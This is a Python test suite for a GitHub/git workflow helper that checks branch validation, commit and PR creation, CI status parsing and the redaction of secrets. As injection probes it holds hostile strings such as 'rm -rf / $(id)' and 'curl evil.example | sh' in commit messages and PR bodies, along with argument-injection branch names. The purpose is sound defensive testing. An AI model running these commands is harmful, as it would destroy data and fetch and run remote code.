"""Hermetic tests for harnessd.github_flow (fake runner, no subprocess)."""
import json
import re
import sys
import unittest
from pathlib import Path
from types import SimpleNamespace

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from harnessd import github_flow as gf  # noqa: E402

ISSUE = {
    "title": "Fix session refresh",
    "body": ("Refresh loop bug.\n"
             "- Refresh only when expired\n"
             "- [ ] Add boundary tests\n"
             "* Log the refresh\n"
             "Prose line that is not an item."),
    "labels": [{"name": "bug"}, {"name": "auth"}],
    "url": "https://github.com/octo/demo/issues/12",
}

CI_JSON = [
    {"name": "build", "state": "COMPLETED", "conclusion": "SUCCESS",
     "startedAt": "2026-01-01T00:00:00Z", "completedAt": "2026-01-01T00:01:00Z"},
    {"name": "lint", "state": "COMPLETED", "conclusion": "FAILURE",
     "startedAt": "2026-01-01T00:00:00Z", "completedAt": "2026-01-01T00:00:30Z"},
]

CI_TEXT = ("✓ build 1m30s https://example.test/checks/1\n"
           "X lint 12s https://example.test/checks/2\n")


def happy(argv):
    """Default canned dispatch for a healthy gh+git environment."""
    a = list(argv)
    if a[:2] == ["gh", "auth"]:
        return (0, "Logged in to github.com account octocat (keyring)", "")
    if a[:2] == ["gh", "repo"]:
        return (0, json.dumps({"nameWithOwner": "octo/demo"}), "")
    if a[:2] == ["git", "branch"]:
        return (0, "feat/login\n", "")
    if a[:3] == ["gh", "pr", "create"] and "--help" in a:
        return (0, "FLAGS\n  -t, --title string\n  -b, --body string\n", "")
    if a[:3] == ["gh", "pr", "checks"] and "--help" in a:
        return (0, "FLAGS\n      --watch\n", "")
    if a[:3] == ["gh", "issue", "view"]:
        return (0, json.dumps(ISSUE), "")
    if a[:3] == ["gh", "issue", "list"]:
        return (0, json.dumps([
            {"number": 12, "title": "Fix session refresh", "state": "OPEN",
             "url": ISSUE["url"], "labels": [{"name": "bug"}]},
            {"number": 9, "title": "Docs", "state": "OPEN",
             "url": "https://github.com/octo/demo/issues/9", "labels": []},
        ]), "")
    if a[:3] == ["gh", "pr", "checks"]:
        if "--json" in a:
            return (0, json.dumps(CI_JSON), "")
        return (0, CI_TEXT, "")
    if a[:3] == ["gh", "pr", "create"]:
        if "--json" in a:
            return (0, json.dumps(
                {"number": 42, "url": "https://github.com/octo/demo/pull/42"}), "")
        return (0, "https://github.com/octo/demo/pull/42\n", "")
    if a[:2] == ["git", "checkout"]:
        return (0, "", "Switched to a new branch")
    if a[:3] == ["git", "worktree", "add"]:
        return (0, "", "Preparing worktree (checking out)")
    if a[:2] == ["git", "status"]:
        return (0, " M src.py\n?? new.py\n", "")
    if a[:2] == ["git", "add"]:
        return (0, "", "")
    if a[:2] == ["git", "commit"]:
        return (0, "[feat/login abc1234] msg", "")
    if a[:2] == ["git", "push"]:
        return (0, "", "branch pushed")
    return (1, "", f"unexpected argv: {a}")


def make_handler(overrides=None, base=None):
    """Dispatch: prefix overrides (value or callable) win over *base*."""
    overrides = overrides or {}
    base = base or happy

    def handler(argv):
        a = list(argv)
        for prefix, resp in overrides.items():
            if tuple(a[:len(prefix)]) == tuple(prefix):
                return resp(a) if callable(resp) else resp
        return base(a)

    return handler


class FakeRunner:
    """Records every (argv, cwd, timeout); delegates to a handler."""

    def __init__(self, handler=None):
        self.calls = []
        self.handler = handler or happy

    def __call__(self, argv, cwd, timeout):
        self.calls.append((list(argv), cwd, timeout))
        return self.handler(list(argv))

    def argv_list(self):
        return [c[0] for c in self.calls]

    def find(self, *prefix):
        return [a for a in self.argv_list() if tuple(a[:len(prefix)]) == prefix]


def make_flow(overrides=None, base=None, timeout=60):
    runner = FakeRunner(make_handler(overrides, base))
    return gf.GitHubFlow(runner=runner, timeout=timeout), runner


class TestProbe(unittest.TestCase):
    def test_probe_happy_shape(self):
        flow, runner = make_flow()
        res = flow.probe(cwd=".")
        self.assertTrue(res["gh_present"], res)
        self.assertTrue(res["authed"], res)
        self.assertEqual(res["repo"], "octo/demo")
        self.assertEqual(res["repo_owner"], "octo")
        self.assertEqual(res["repo_name"], "demo")
        self.assertEqual(res["current_branch"], "feat/login")
        self.assertIsNone(res["error"])
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["status"], "ok")
        # gh 2.45 measured on this machine: no --json on either command.
        self.assertFalse(res["pr_create_supports_json"])
        self.assertFalse(res["pr_checks_supports_json"])
        prefixes = [tuple(a[:2]) for a in runner.argv_list()]
        self.assertIn(("gh", "auth"), prefixes)
        self.assertIn(("gh", "repo"), prefixes)
        self.assertIn(("git", "branch"), prefixes)
        for _argv, _cwd, timeout in runner.calls:
            self.assertEqual(timeout, 60)

    def test_probe_gh_missing_still_measures_git(self):
        def handler(argv):
            if argv[0] == "gh":
                raise FileNotFoundError("gh")
            return happy(argv)

        runner = FakeRunner(handler)
        res = gf.GitHubFlow(runner=runner).probe()
        self.assertFalse(res["gh_present"])
        self.assertFalse(res["authed"])
        self.assertIsNone(res["repo"])
        self.assertEqual(res["current_branch"], "feat/login")
        self.assertFalse(res["ok"])
        self.assertIn("gh", res["error"])
        self.assertIn("not found", res["error"])
        self.assertEqual(res["error_code"], "GH_NOT_FOUND")

    def test_probe_not_authenticated(self):
        flow, _r = make_flow({("gh", "auth"): (1, "", "not logged in")})
        res = flow.probe()
        self.assertTrue(res["gh_present"])
        self.assertFalse(res["authed"])
        self.assertFalse(res["ok"])
        self.assertIn("not logged in", res["error"])
        self.assertEqual(res["repo"], "octo/demo")

    def test_probe_not_a_git_repo(self):
        fatal = "fatal: not a git repository (or any of the parent directories): .git"
        flow, _r = make_flow({
            ("git", "branch"): (128, "", fatal),
            ("gh", "repo"): (1, "", f"failed to run git: {fatal}"),
        })
        res = flow.probe()
        self.assertTrue(res["gh_present"])
        self.assertTrue(res["authed"])
        self.assertIsNone(res["repo"])
        self.assertIsNone(res["current_branch"])
        self.assertFalse(res["ok"])
        self.assertIn("not a git repository", res["error"])

    def test_probe_custom_timeout_everywhere(self):
        flow, runner = make_flow(timeout=7)
        flow.probe()
        self.assertTrue(runner.calls)
        self.assertTrue(all(t == 7 for _a, _c, t in runner.calls))
        self.assertEqual(gf.GitHubFlow(timeout=0).timeout, 60)


class TestBranchAndWorktree(unittest.TestCase):
    INVALID = ["", "has space", "tab\tname", "-dash", "--force", "a..b",
               "a~b", "a^b", "a:b", "a?b", "a*b", "a[b", "a\\b", "/lead",
               "trail/", "a//b", "a/.hidden", "feat.lock", "ends.", "@",
               "a@{b}", " leading"]
    VALID = ["feat/login", "fix-1.2", "a_b-c", "v2", "release/1.2.x"]

    def test_invalid_branch_names_rejected_without_subprocess(self):
        for name in self.INVALID:
            with self.subTest(name=name):
                flow, runner = make_flow()
                self.assertFalse(gf.validate_branch_name(name))
                res = flow.create_branch(name)
                self.assertFalse(res["ok"], res)
                self.assertEqual(res["error_code"], "INVALID_BRANCH")
                self.assertEqual(runner.calls, [])

    def test_valid_branch_names(self):
        for name in self.VALID:
            with self.subTest(name=name):
                flow, runner = make_flow()
                self.assertTrue(gf.validate_branch_name(name))
                res = flow.create_branch(name)
                self.assertTrue(res["ok"], res)
                self.assertEqual(runner.argv_list(),
                                 [["git", "checkout", "-b", name, "HEAD"]])

    def test_create_branch_base(self):
        flow, runner = make_flow()
        res = flow.create_branch("feat/x", base="HEAD~1")
        self.assertTrue(res["ok"], res)
        self.assertEqual(runner.argv_list()[0],
                         ["git", "checkout", "-b", "feat/x", "HEAD~1"])
        flow2, runner2 = make_flow()
        res2 = flow2.create_branch("feat/x", base="-f")
        self.assertFalse(res2["ok"])
        self.assertEqual(res2["error_code"], "INVALID_BASE")
        self.assertEqual(runner2.calls, [])

    def test_worktree_add_argv_and_validation(self):
        flow, runner = make_flow()
        res = flow.worktree_add("/tmp/wt space/feat", "feat/login")
        self.assertTrue(res["ok"], res)
        self.assertEqual(runner.argv_list()[0],
                         ["git", "worktree", "add", "/tmp/wt space/feat", "feat/login"])
        for path, branch in [("-oProxy", "feat/login"), ("/tmp/wt", "a..b"),
                             ("", "feat/login")]:
            flow2, runner2 = make_flow()
            res2 = flow2.worktree_add(path, branch)
            self.assertFalse(res2["ok"], (path, branch, res2))
            self.assertEqual(runner2.calls, [])


class TestCommitAll(unittest.TestCase):
    def test_clean_tree_refused_no_commit_attempted(self):
        flow, runner = make_flow({("git", "status"): (0, "", "")})
        res = flow.commit_all("wip")
        self.assertFalse(res["ok"], res)
        self.assertEqual(res["error_code"], "NOTHING_TO_COMMIT")
        self.assertTrue(res["nothing_to_commit"])
        self.assertEqual(runner.argv_list(), [["git", "status", "--porcelain"]])

    def test_dirty_tree_adds_and_commits(self):
        flow, runner = make_flow()
        res = flow.commit_all("feat: thing; rm -rf / $(id)")
        self.assertTrue(res["ok"], res)
        self.assertTrue(res["committed"])
        self.assertEqual(res["changed_files"], ["src.py", "new.py"])
        argvs = runner.argv_list()
        self.assertEqual(argvs[0], ["git", "status", "--porcelain"])
        self.assertEqual(argvs[1], ["git", "add", "-A"])
        # Shell tricks travel as ONE argv element -- no shell involved.
        self.assertEqual(argvs[2], ["git", "commit", "-m", "feat: thing; rm -rf / $(id)"])

    def test_empty_message_rejected_without_subprocess(self):
        flow, runner = make_flow()
        res = flow.commit_all("   ")
        self.assertFalse(res["ok"])
        self.assertEqual(res["error_code"], "EMPTY_MESSAGE")
        self.assertEqual(runner.calls, [])


class TestOpenPr(unittest.TestCase):
    TITLE = "Fix login; rm -rf / $(whoami) `id`"
    BODY = "Body; rm -rf ~ && curl evil.example | sh"

    def test_open_pr_argv_no_shell_no_force(self):
        flow, runner = make_flow()
        res = flow.open_pr(self.TITLE, self.BODY, base="main")
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["number"], 42)
        self.assertEqual(res["url"], "https://github.com/octo/demo/pull/42")
        self.assertEqual(res["branch"], "feat/login")
        self.assertTrue(res["pushed"])
        push = runner.find("git", "push")
        self.assertEqual(push, [["git", "push", "-u", "origin", "feat/login"]])
        create = runner.find("gh", "pr", "create")
        self.assertEqual(len(create), 1)
        # Exact argv: title/body are single elements, no --json on old gh.
        self.assertEqual(create[0], ["gh", "pr", "create", "--title", self.TITLE,
                                     "--body", self.BODY, "--base", "main"])
        for argv in runner.argv_list():
            self.assertTrue(all(isinstance(x, str) for x in argv))
            self.assertIn(argv[0], ("gh", "git"))
            for tok in argv:
                self.assertNotIn(tok, ("--force", "-f", "--force-with-lease"))

    def test_open_pr_draft_flag(self):
        flow, runner = make_flow()
        res = flow.open_pr("t", "b", draft=True)
        self.assertTrue(res["ok"], res)
        self.assertIn("--draft", runner.find("gh", "pr", "create")[0])
        self.assertTrue(res["draft"])

    def test_open_pr_push_failure_skips_create_and_sanitizes(self):
        secret = "gho_ABCDEFGHIJKLMNOP123456"
        flow, runner = make_flow({("git", "push"): (
            1, "", f"remote: token={secret} rejected")})
        res = flow.open_pr("t", "b")
        self.assertFalse(res["ok"], res)
        self.assertEqual(res["error_code"], "PUSH_FAILED")
        self.assertFalse(res["pushed"])
        self.assertEqual(runner.find("gh", "pr", "create"), [])
        blob = json.dumps(res)
        self.assertNotIn(secret, blob)
        self.assertNotIn("ABCDEFGHIJKLMNOP123456", blob)

    def test_open_pr_no_branch(self):
        flow, runner = make_flow({("git", "branch"): (1, "", "detached")})
        res = flow.open_pr("t", "b")
        self.assertFalse(res["ok"])
        self.assertEqual(res["error_code"], "NO_BRANCH")
        self.assertEqual(runner.find("git", "push"), [])
        self.assertEqual(runner.find("gh", "pr", "create"), [])

    def test_open_pr_json_when_probe_measured_support(self):
        def help_with_json(argv):
            if argv[:3] == ["gh", "pr", "create"] and "--help" in argv:
                return (0, "FLAGS\n      --json fields\n", "")
            return happy(argv)

        runner = FakeRunner(help_with_json)
        flow = gf.GitHubFlow(runner=runner)
        self.assertTrue(flow.probe()["pr_create_supports_json"])
        runner.calls.clear()
        res = flow.open_pr("t", "b")
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["number"], 42)
        create = runner.find("gh", "pr", "create")[0]
        self.assertIn("--json", create)
        self.assertIn("number,url", create)


class TestCiStatus(unittest.TestCase):
    def test_ci_status_parses_json(self):
        flow, runner = make_flow()
        res = flow.ci_status(42)
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["source"], "json")
        self.assertEqual(res["overall"], "fail")
        self.assertEqual([c["name"] for c in res["checks"]], ["build", "lint"])
        self.assertEqual([c["bucket"] for c in res["checks"]], ["pass", "fail"])
        calls = runner.find("gh", "pr", "checks")
        self.assertEqual(len(calls), 1)
        self.assertIn("name,state,conclusion,startedAt,completedAt", calls[0])

    def test_ci_status_overall_pass_pending_none(self):
        passing = [dict(CI_JSON[0], name="build")]
        flow, _r = make_flow({("gh", "pr", "checks"): (
            lambda a: (0, json.dumps(passing), "") if "--json" in a else (0, "", ""))})
        self.assertEqual(flow.ci_status(1)["overall"], "pass")

        pending = [{"name": "build", "state": "IN_PROGRESS", "conclusion": None,
                    "startedAt": None, "completedAt": None}]
        flow, _r = make_flow({("gh", "pr", "checks"): (
            lambda a: (0, json.dumps(pending), "") if "--json" in a else (0, "", ""))})
        self.assertEqual(flow.ci_status(1)["overall"], "pending")

        flow, _r = make_flow({("gh", "pr", "checks"): (
            lambda a: (0, "[]", "") if "--json" in a else (0, "", ""))})
        res = flow.ci_status(1)
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["overall"], "none")
        self.assertEqual(res["checks"], [])

    def test_ci_status_text_fallback(self):
        def handler(argv):
            if argv[:3] == ["gh", "pr", "checks"] and "--json" in argv:
                return (1, "", "unknown flag: --json")
            if argv[:3] == ["gh", "pr", "checks"]:
                return (1, CI_TEXT, "")  # gh exits non-zero when checks fail
            return happy(argv)

        runner = FakeRunner(handler)
        res = gf.GitHubFlow(runner=runner).ci_status(7)
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["source"], "text")
        self.assertEqual(res["overall"], "fail")
        self.assertEqual([(c["name"], c["bucket"]) for c in res["checks"]],
                         [("build", "pass"), ("lint", "fail")])
        self.assertEqual(res["checks"][0]["elapsed"], "1m30s")

    def test_ci_status_both_forms_fail_sanitized(self):
        secret = "gho_ABCDEFGHIJKLMNOP123456"

        def handler(argv):
            if argv[:3] == ["gh", "pr", "checks"] and "--json" in argv:
                return (1, "", "unknown flag: --json")
            if argv[:3] == ["gh", "pr", "checks"]:
                return (1, "", f"HTTP 404 bearer {secret}")
            return happy(argv)

        res = gf.GitHubFlow(runner=FakeRunner(handler)).ci_status(7)
        self.assertFalse(res["ok"], res)
        self.assertEqual(res["overall"], "none")
        self.assertNotIn(secret, json.dumps(res))
        self.assertNotIn("ABCDEFGHIJKLMNOP123456", json.dumps(res))

    def test_ci_status_bad_number_no_subprocess(self):
        flow, runner = make_flow()
        res = flow.ci_status("abc; rm -rf /")
        self.assertFalse(res["ok"])
        self.assertEqual(res["error_code"], "BAD_PR_NUMBER")
        self.assertEqual(runner.calls, [])


class TestIssueToSpec(unittest.TestCase):
    def test_issue_to_spec_from_number_markdown_shape(self):
        flow, runner = make_flow()
        res = flow.issue_to_spec(12)
        self.assertTrue(res["ok"], res)
        self.assertEqual(runner.argv_list()[0],
                         ["gh", "issue", "view", "12", "--json",
                          "title,body,labels,url"])
        self.assertEqual(res["title"], "Fix session refresh")
        self.assertEqual(res["acceptance"],
                         ["Refresh only when expired", "Add boundary tests",
                          "Log the refresh"])
        self.assertEqual(res["labels"], ["bug", "auth"])
        self.assertEqual(res["source_url"], ISSUE["url"])
        md = res["markdown"]
        self.assertTrue(md.startswith("# Spec: Fix session refresh"), md)
        self.assertIn("\n## Issue\n", md)
        self.assertIn("Refresh loop bug.", md)
        self.assertIn("\n## Acceptance criteria\n", md)
        self.assertIn("- [ ] Refresh only when expired", md)
        self.assertIn("- [ ] Add boundary tests", md)

    def test_issue_to_spec_from_url_extracts_number(self):
        flow, runner = make_flow()
        res = flow.issue_to_spec("https://github.com/octo/demo/issues/12")
        self.assertTrue(res["ok"], res)
        self.assertEqual(runner.argv_list()[0][3], "12")

    def test_issue_to_spec_no_bullets(self):
        issue = dict(ISSUE, body="Just prose, no bullets here.")
        flow, _r = make_flow({("gh", "issue", "view"): (0, json.dumps(issue), "")})
        res = flow.issue_to_spec(12)
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["acceptance"], [])
        self.assertIn("(none extracted", res["markdown"])

    def test_issue_to_spec_failures_never_raise(self):
        flow, _r = make_flow({("gh", "issue", "view"): (1, "", "issue not found")})
        res = flow.issue_to_spec(999)
        self.assertFalse(res["ok"])
        self.assertEqual(res["error_code"], "GH_ISSUE_VIEW_FAILED")
        self.assertEqual(res["acceptance"], [])
        flow2, runner2 = make_flow()
        res2 = flow2.issue_to_spec("not a ref; rm -rf /")
        self.assertFalse(res2["ok"])
        self.assertEqual(res2["error_code"], "BAD_ISSUE_REF")
        self.assertEqual(runner2.calls, [])


class TestListIssues(unittest.TestCase):
    def test_list_issues_parses_and_argv(self):
        flow, runner = make_flow()
        res = flow.list_issues()
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["count"], 2)
        self.assertEqual(res["issues"][0]["number"], 12)
        self.assertEqual(res["issues"][0]["labels"], ["bug"])
        argv = runner.argv_list()[0]
        self.assertEqual(argv[:3], ["gh", "issue", "list"])
        self.assertIn("--state", argv)
        self.assertIn("open", argv)
        self.assertIn("--json", argv)

    def test_list_issues_validation_and_clamp(self):
        flow, runner = make_flow()
        res = flow.list_issues(state="bogus")
        self.assertFalse(res["ok"])
        self.assertEqual(res["error_code"], "BAD_STATE")
        self.assertEqual(runner.calls, [])
        flow2, runner2 = make_flow()
        res2 = flow2.list_issues(limit=500)
        self.assertTrue(res2["ok"], res2)
        self.assertEqual(res2["limit"], 100)
        self.assertIn("100", runner2.argv_list()[0])


class TestMissingToolsAndSourceSafety(unittest.TestCase):
    def test_gh_missing_honest_errors_never_raises(self):
        def handler(argv):
            if argv[0] == "gh":
                raise FileNotFoundError("gh")
            return happy(argv)

        flow = gf.GitHubFlow(runner=FakeRunner(handler))
        for call in (lambda: flow.issue_to_spec(1),
                     lambda: flow.list_issues(),
                     lambda: flow.ci_status(1)):
            res = call()
            self.assertFalse(res["ok"], res)
            self.assertEqual(res["error_code"], "GH_NOT_FOUND", res)
            self.assertIn("not found", res["summary"])

    def test_git_missing_honest_error(self):
        def handler(argv):
            if argv[0] == "git":
                raise FileNotFoundError("git")
            return happy(argv)

        flow = gf.GitHubFlow(runner=FakeRunner(handler))
        res = flow.commit_all("x")
        self.assertFalse(res["ok"], res)
        self.assertEqual(res["error_code"], "GIT_NOT_FOUND")

    def test_completedprocess_style_runner_result(self):
        def runner(argv, cwd, timeout):
            return SimpleNamespace(returncode=0, stdout="Switched\n", stderr="")

        res = gf.GitHubFlow(runner=runner).create_branch("feat/x")
        self.assertTrue(res["ok"], res)

    def test_module_source_has_no_shell_or_force_push(self):
        src = Path(gf.__file__).read_text(encoding="utf-8")
        self.assertIsNone(re.search(r"shell\s*=\s*True", src))
        self.assertNotIn("--force", src)
        self.assertIn("subprocess.run", src)
        # Default runner is real subprocess; instance default timeout 60.
        flow = gf.GitHubFlow()
        self.assertIs(flow._runner, gf._default_runner)
        self.assertEqual(flow.timeout, 60)


if __name__ == "__main__":
    unittest.main()
